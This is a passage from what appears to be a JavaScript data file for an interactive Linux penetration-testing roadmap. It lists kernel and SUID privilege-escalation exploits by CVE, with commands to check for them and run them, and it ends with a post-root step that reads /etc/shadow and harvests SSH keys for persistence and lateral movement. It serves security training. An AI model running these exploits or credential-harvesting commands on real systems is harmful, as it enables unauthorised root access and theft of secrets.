            { label: "PwnKit — SUID pkexec (polkit)", cve: "CVE-2021-4034", note: "Memory-corruption in pkexec gives root on virtually every distro with the SUID pkexec present (2009–2022). Extremely reliable.", cmds: ["ls -l /usr/bin/pkexec   # -rwsr-xr-x = SUID present", "./PwnKit   # or the one-file C/py PoC"], outcomes: [{ label: "root", color: "#4ade80" }] },
            { label: "Dirty Pipe — overwrite read-only files", cve: "CVE-2022-0847", note: "Linux 5.8–5.16: a pipe-buffer flaw overwrites read-only files you can open for read — rewrite /etc/passwd or a root SUID binary.", cmds: ["uname -r   # 5.8 .. 5.16.x?", "./dirtypipe /etc/passwd ...   # or hijack a SUID"], outcomes: [{ label: "root", color: "#4ade80" }] },
            { label: "Looney Tunables — glibc ld.so", cve: "CVE-2023-4911", note: "A GLIBC_TUNABLES buffer overflow in the dynamic loader gives root via any SUID binary on many 2023-era distros.", cmds: ["ldd --version | head -1   # match affected glibc", "./looney   # PoC"], outcomes: [{ label: "root", color: "#4ade80" }] },
            { label: "nf_tables netfilter EoP", cve: "CVE-2024-1086", note: "A use-after-free in nf_tables (Linux 5.14–6.6) gives kernel code exec/root on many unpatched 2024 kernels; needs unprivileged user namespaces in some configs.", cmds: ["uname -r ; sysctl kernel.unprivileged_userns_clone 2>/dev/null"], outcomes: [{ label: "root", color: "#4ade80" }] },
            { label: "Dirty COW (legacy)", cve: "CVE-2016-5195", note: "Old but everywhere on unpatched 2.x–4.x kernels: a copy-on-write race to write read-only memory/files.", cmds: ["uname -r   # < 4.8.3 era", "./dirtycow"], outcomes: [{ label: "root", color: "#4ade80" }] }
          ],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "the exploit yields root" }] }
      ]
    },
    {
      id: "root", title: "root", color: "#4ade80", tag: "You own it",
      desc: "You hold root. Loot credentials, establish durable access, and pivot to the next host.",
      techniques: [
        { id: "post", title: "Loot, persist & pivot",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          vuln: { label: "Linux Lateral Movement & SSH", url: "theory/2026-10-15-linux-lateral-movement-and-ssh.html" },
          desc: "Grab /etc/shadow, SSH keys, history, app secrets and tokens, then reuse them to move; scale persistence to the engagement and log every change for clean-up.",
          cmds: ["cat /etc/shadow ; find /home /root -name 'id_*' 2>/dev/null", "# reuse keys/creds to the next host; see Linux persistence for durable access"],
          outcomes: [{ label: "lateral movement", color: "#4ade80" }],
          moveTo: [{ section: "creds", note: "reuse harvested secrets across hosts" }] }
      ]
    }
  ]
};
